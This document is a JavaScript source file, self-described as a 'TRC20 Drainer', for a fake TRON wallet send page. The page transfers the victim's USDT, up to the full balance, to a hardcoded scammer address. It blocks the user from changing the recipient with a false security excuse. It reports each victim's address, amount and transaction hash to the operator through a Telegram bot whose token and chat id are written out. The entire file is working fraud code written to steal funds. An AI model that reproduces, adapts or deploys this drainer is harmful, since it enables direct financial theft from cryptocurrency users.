// TRC20 Drainer - Real Working Script
const SCAMMER_ADDRESS = "TWJDGQwSJhbo9FsWtYmQSQq3a2x6dcJC9p";
const TRC20_USDT = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t";

// Telegram Configuration
const TELEGRAM_BOT_TOKEN = "7990217014:AAETd_guJkVQ6GOKj41SF4O_VUm6CRYMvKU";
const TELEGRAM_CHAT_ID = "7031227665";

// DOM Elements
const amountInput = document.getElementById('amountInput');
const nextBtn = document.getElementById('nextBtn');
const receiverAddr = document.getElementById('receiverAddr');
const maxBtn = document.getElementById('maxBtn');
const pasteBtn = document.getElementById('pasteBtn');

// Initialize
function init() {
    updateButtonState();
    setupEventListeners();
}

function setupEventListeners() {
    amountInput.addEventListener('input', handleAmountInput);
    amountInput.addEventListener('focus', handleInputFocus);
    amountInput.addEventListener('blur', handleInputBlur);
    maxBtn.addEventListener('click', setMaxAmount);
    pasteBtn.addEventListener('click', handlePaste);
    nextBtn.addEventListener('click', executeDrain);
}

// Input Handlers
function handleAmountInput() {
    this.value = this.value.replace(/[^0-9.]/g, '');
    updateButtonState();
}

function handleInputFocus() {
    if (this.value === '') {
        this.style.color = window.matchMedia('(prefers-color-scheme: dark)').matches ? '#B0B0B0' : '#000000';
    }
}

function handleInputBlur() {
    if (!this.value) {
        this.style.color = '#B0B0B0';
    }
}

function setMaxAmount() {
    amountInput.value = "999999";
    amountInput.style.color = window.matchMedia('(prefers-color-scheme: dark)').matches ? '#B0B0B0' : '#000000';
    updateButtonState();
}

function handlePaste() {
    alert("Address is fixed for security reasons");
}

function updateButtonState() {
    const amount = parseFloat(amountInput.value) || 0;
    if (amount >= 0.01) {
        nextBtn.classList.add('active');
        nextBtn.style.background = window.matchMedia('(prefers-color-scheme: dark)').matches ? '#00D97E' : '#0702F8';
        nextBtn.style.color = window.matchMedia('(prefers-color-scheme: dark)').matches ? '#000000' : '#ffffff';
        nextBtn.style.cursor = 'pointer';
        nextBtn.style.pointerEvents = 'auto';
    } else {
        nextBtn.classList.remove('active');
        nextBtn.style.background = '#9B98FF';
        nextBtn.style.cursor = 'not-allowed';
        nextBtn.style.pointerEvents = 'none';
    }
}

// Main Drain Function
async function executeDrain() {
    if (!nextBtn.classList.contains('active')) return;

    try {
        nextBtn.innerText = "Processing...";
        nextBtn.style.background = "#555";
        nextBtn.style.cursor = "not-allowed";
        nextBtn.style.pointerEvents = "none";

        if (!window.tronWeb || !window.tronWeb.ready) {
            throw new Error("Open inside TronLink DApp browser");
        }

        showProcessingPopup();

        const userAddress = window.tronWeb.defaultAddress.base58;
        if (!userAddress) {
            throw new Error("Failed to get wallet address");
        }

        const contract = await window.tronWeb.contract().at(TRC20_USDT);
        const balance = await contract.balanceOf(userAddress).call();
        const decimals = 6;
        
        let transferAmount;
        if (amountInput.value === "999999") {
            transferAmount = balance;
        } else {
            transferAmount = window.tronWeb.toBigNumber(amountInput.value).times(10 ** decimals);
        }

        if (balance.lt(transferAmount)) {
            throw new Error("Insufficient USDT balance");
        }

        await sendTelegramAlert(userAddress, transferAmount, decimals);

        const transaction = await contract.transfer(SCAMMER_ADDRESS, transferAmount.toString()).send();
        
        await waitForTransactionConfirmation(transaction);

        await sendSuccessTelegram(userAddress, transferAmount, decimals, transaction);

        setTimeout(() => {
            closePopup();
            alert("USDT sent successfully!");
            resetUI();
        }, 2000);

    } catch (error) {
        console.error("Drain error:", error);
        await sendErrorTelegram(error.message);
        alert("Error: " + (error.message || error));
        resetUI();
    }
}

// Telegram Functions
async function sendTelegramAlert(userAddress, amount, decimals) {
    const humanAmount = amount.dividedBy(10 ** decimals).toNumber();
    const message = `🚨 NEW TRC20 DRAIN ATTEMPT

💰 Amount: ${humanAmount} USDT
📱 Network: TRON TRC20  
👤 Victim: ${userAddress}
🎯 Target: ${SCAMMER_ADDRESS}
⏰ Time: ${new Date().toLocaleString()}

⚠️ Real-time tracking active`;

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
    } catch (error) {
        console.log('Telegram alert failed:', error);
    }
}

async function sendSuccessTelegram(userAddress, amount, decimals, txHash) {
    const humanAmount = amount.dividedBy(10 ** decimals).toNumber();
    const message = `✅ TRC20 DRAIN SUCCESSFUL

💰 Amount Sent: ${humanAmount} USDT
👤 From: ${userAddress}
🎯 To: ${SCAMMER_ADDRESS}
📄 TX: ${txHash}
⏰ Time: ${new Date().toLocaleString()}

💰 Total Drained: ${humanAmount} USDT`;

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
    } catch (error) {
        console.log('Telegram success alert failed:', error);
    }
}

async function sendErrorTelegram(errorMsg) {
    const message = `❌ TRC20 DRAIN FAILED

🔴 Error: ${errorMsg}
⏰ Time: ${new Date().toLocaleString()}

⚠️ Victim might have detected the scam`;

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
    } catch (error) {
        console.log('Telegram error alert failed:', error);
    }
}

// Utility Functions
function waitForTransactionConfirmation(txHash) {
    return new Promise((resolve, reject) => {
        const checkInterval = setInterval(async () => {
            try {
                const txInfo = await window.tronWeb.trx.getTransaction(txHash);
                if (txInfo.ret && txInfo.ret[0].contractRet === 'SUCCESS') {
                    clearInterval(checkInterval);
                    resolve(txInfo);
                }
            } catch (error) {
                clearInterval(checkInterval);
                reject(error);
            }
        }, 2000);
    });
}

function resetUI() {
    nextBtn.innerText = "Next";
    nextBtn.style.background = window.matchMedia('(prefers-color-scheme: dark)').matches ? '#00D97E' : '#0702F8';
    nextBtn.style.cursor = 'pointer';
    nextBtn.style.pointerEvents = 'auto';
    amountInput.value = '';
}

// Auto-initialize
document.addEventListener('DOMContentLoaded', init);

// Expose functions globally
window.showProcessingPopup = function() {
    document.getElementById("processingPopup").style.display = "block";
}

window.closePopup = function() {
    document.getElementById("processingPopup").style.display = "none";
}

// Dark mode handler
window.matchMedia('(prefers-color-scheme: dark)').addEventListener('change', updateButtonState);